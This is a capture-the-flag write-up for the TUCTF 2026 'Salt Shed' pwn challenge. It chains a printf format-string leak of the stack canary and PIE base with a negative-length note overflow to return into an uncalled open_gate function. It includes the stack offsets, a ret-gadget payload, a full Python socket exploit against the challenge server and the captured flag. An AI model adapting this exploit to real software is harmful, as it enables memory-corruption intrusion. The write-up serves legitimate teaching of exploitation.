# Salt Shed

**TUCTF 2026**

**Category:** Pwn  
**Challenge:** Salt Shed  
**Service:** `chal.tuctf.com:30008`

### Overview

The challenge provides a small, dynamically linked x86-64 ELF and a remote order-book service. The menu lets me add a truck order, display the board, and attach a note. The foreman is supposed to open the gate only for the night supervisor. My objective was to reach the otherwise uncalled `open_gate` function and recover the flag from the remote process.

The final exploit combines two flaws: the board treats a user-controlled truck name as a `printf` format string, and the note editor accepts a negative length that allows a stack overflow. The format string reveals the stack canary and a PIE code pointer. After calculating the binary base, I could preserve the canary and redirect execution to `open_gate`.

```text
Create an order with a format-string truck name
    → display the board and leak the canary and a code pointer
    → calculate the PIE base
    → select the order and enter note length -1
    → overflow the note buffer while preserving the canary
    → return through an alignment gadget into open_gate
    → read the remote flag
```

### Binary reconnaissance

The supplied executable retains its function symbols. Its relevant functions are `add_order`, `show_board`, `pick`, `write_note`, `read_note`, and `open_gate`. The protection check reported:

```text
Full RELRO | Canary found | NX enabled | PIE enabled
```

`open_gate` is at PIE-relative offset `0x11c9`. Its disassembly calls `getenv("SHED_FLAG")`, prints the result, and exits. When I reached it in the local binary, where that environment variable was absent, it printed `(ask an admin)`. The remote instance supplied the actual flag.

The menu itself contains no option that calls `open_gate`. I therefore needed a control-flow redirect rather than a valid supervisor order number.

### Truck name as a format string

`add_order` reads at most 31 truck-name characters into a 32-byte field. `show_board` later passes that field directly as the format argument to `printf`:

```asm
15e6: lea    rdx,[rip+0x2a53]    # book
15f0: mov    rdi,rax             # address of truck name
15f8: call   printf@plt
```

The call has no fixed format string such as `"%s"`. A name containing `%31$p` therefore prints a word selected from the values accessible to `printf`. I enumerated positional `%p` arguments locally, identified a stack canary and a PIE-relative code pointer, and combined the two leaks into one truck name.

The offsets differed between the local launch and the remote service, so I did not carry local stack positions into the final exploit:

| Environment | Canary | PIE pointer | Calculation |
|---|---|---|---|
| Local test | `%31$p` | `%9$p` | pointer minus `0x17eb` |
| Remote service | `%29$p` | `%32$p` | pointer minus `0x176b` |

For example, the remote scan printed `0x8c9c044f0292f300` at position 29. Its zero low byte made it a canary candidate. I then tested the value against the overflow rather than relying on its appearance alone. Position 32 leaked an address at `main` (`0x176b` relative to the PIE base). In a separate remote run, `%9$p - 0x17eb` and `%32$p - 0x176b` produced the same page-aligned base.

### Negative note length and stack layout

`write_note` rejects a length only if it is **greater** than 64:

```asm
1693: call   read_int
169b: cmp    DWORD PTR [rbp-0x6c],0x40
169f: jle    16b5             # signed comparison
```

Thus `-1` passes. `read_note` checks whether its character counter equals the supplied length before reading another byte. Starting at zero, the counter does not equal `-1`, so the routine keeps copying input until a newline or end of input. It writes into the 64-byte local buffer in `write_note` without enforcing the buffer's capacity.

The relevant `write_note` stack positions, measured from the start of that buffer at `[rbp-0x60]`, are:

```text
Offset    Contents
0x00      64-byte note buffer
0x48      8-byte stack canary
0x58      saved RBX
0x60      saved RBP
0x68      saved return address
```

Consequently, the payload needs 72 padding bytes before the canary and 104 bytes before the saved return address. `write_note` copies only the first 64 bytes into the order book; the exploitable write occurs in its stack frame before that copy.

### Verifying the control-flow chain

I tested the overflow on the local binary first. Using the local `%31$p` canary and `%9$p` PIE leak, I sent `A * 72`, the original canary, 24 padding bytes, and the calculated address of `open_gate`. The local process printed:

```text
Noted.

The gate rolls open and the foreman hands you a slip: (ask an admin)
```

The same direct return did not initially print the gate message remotely. The first remote attempt had used the local canary position `%31$p`; a remote scan showed that this position was not the canary there. After switching to `%29$p`, I made two controlled checks:

1. I overflowed only as far as the canary, restored the leaked value, and selected menu option `4`. The service replied `Drive safe.`, confirming the canary and its offset.
2. I also overwrote the saved return address with the normal continuation in `main` at PIE base `+ 0x17f2`. The service again replied `Drive safe.`. Two independent code-pointer leaks agreed on the PIE base, confirming the return-address position and address calculation.

Returning directly to `open_gate` still ended after `Noted.`. The successful adjustment was an additional `ret` instruction at PIE-relative offset `0x1420` before `open_gate`. This shifts the stack by eight bytes and restores the alignment expected by the x86-64 calling convention when `open_gate` calls libc. The observed success is consistent with a stack-alignment problem at the libc call. The earlier checks also supported the canary, PIE calculation, and overwrite offset, so the alignment gadget was the decisive change.

The final return chain was:

```python
payload = (
    b"A" * 72
    + p64(canary)
    + b"B" * 24
    + p64(pie_base + 0x1420)  # ret; align the stack
    + p64(pie_base + 0x11c9)  # open_gate
)
```

### Exploit flow

1. Inspect the ELF protections and identify the uncalled `open_gate` function at PIE-relative offset `0x11c9`.
2. Supply positional `%p` specifiers as a truck name, then display the board to leak the remote stack canary (`%29$p`) and a code pointer (`%32$p`).
3. Subtract `0x176b` from the leaked code pointer to calculate the PIE base.
4. Select the order, provide `-1` as the note length, and overflow the local buffer past its nominal 64-byte capacity.
5. Preserve the leaked canary and overwrite the saved return address with an alignment `ret` gadget followed by `open_gate`.
6. Read the flag printed by `open_gate` on the remote service.

### Complete exploit

This standard-library Python script creates an order, leaks fresh process values, exploits the negative-length note, and prints the remote response. It retries with a fresh connection when a randomized payload contains a newline, because `read_note` would otherwise stop before the return chain is complete. The code below is the recorded exploit, using only the Python standard library.

```python
#!/usr/bin/env python3
import re
import socket
import struct

HOST, PORT = "chal.tuctf.com", 30008


def receive_until(sock, marker):
    data = bytearray()
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            raise EOFError(f"Connection closed before {marker!r}")
        data.extend(chunk)
    return bytes(data)


for attempt in range(1, 7):
    try:
        with socket.create_connection((HOST, PORT), timeout=10) as sock:
            sock.settimeout(10)

            # A 32-byte name is sufficient for both positional leaks.
            sock.sendall(b"1\n%29$p|%32$p\n2\n3\n")
            output = receive_until(sock, b"Order number:")
            match = re.search(
                rb"0\.\s*(0x[0-9a-f]+)\|(0x[0-9a-f]+)", output
            )
            if not match:
                raise ValueError("Could not parse the format-string leaks")

            canary = int(match.group(1), 16)
            pie_base = int(match.group(2), 16) - 0x176b
            if canary & 0xff or pie_base & 0xfff:
                raise ValueError("Canary or PIE base failed validation")

            p64 = lambda value: struct.pack("<Q", value)
            payload = (
                b"A" * 72
                + p64(canary)
                + b"B" * 24
                + p64(pie_base + 0x1420)
                + p64(pie_base + 0x11c9)
            )
            if b"\n" in payload:
                continue

            sock.sendall(b"0\n-1\n")
            receive_until(sock, b"Note:")
            sock.sendall(payload + b"\n")

            response = bytearray()
            try:
                while True:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    response.extend(chunk)
            except socket.timeout:
                pass

            print(response.decode("utf-8", "backslashreplace"))
            if b"gate rolls open" in response:
                break
    except (OSError, EOFError, ValueError) as error:
        print(f"Attempt {attempt}: {error}")
```

The successful remote run returned:

```text
Noted.

The gate rolls open and the foreman hands you a slip: TUCTF{s4lt_th3_r04ds_n0t_th3_st4ck_ea96e396}
```

### Flag

```text
TUCTF{s4lt_th3_r04ds_n0t_th3_st4ck_ea96e396}
```

### Takeaway

Salt Shed required chaining an information disclosure with a control-flow vulnerability. The format-string truck name leaked the stack canary and a PIE code pointer, but did not by itself change execution. The note editor's signed comparison accepted `-1`, allowing a newline-terminated write to overrun its 64-byte local buffer. Combining those primitives let me preserve the canary and return into the otherwise unreachable `open_gate` function.

The most instructive part was debugging the transition from a local proof of concept to the remote service. The positional format-string arguments were different, so reusing local leak offsets initially failed. After validating the remote canary and PIE base independently, an extra `ret` gadget aligned the stack for the final call. The successful exploit depended on verifying each assumption, not just assembling a return payload.
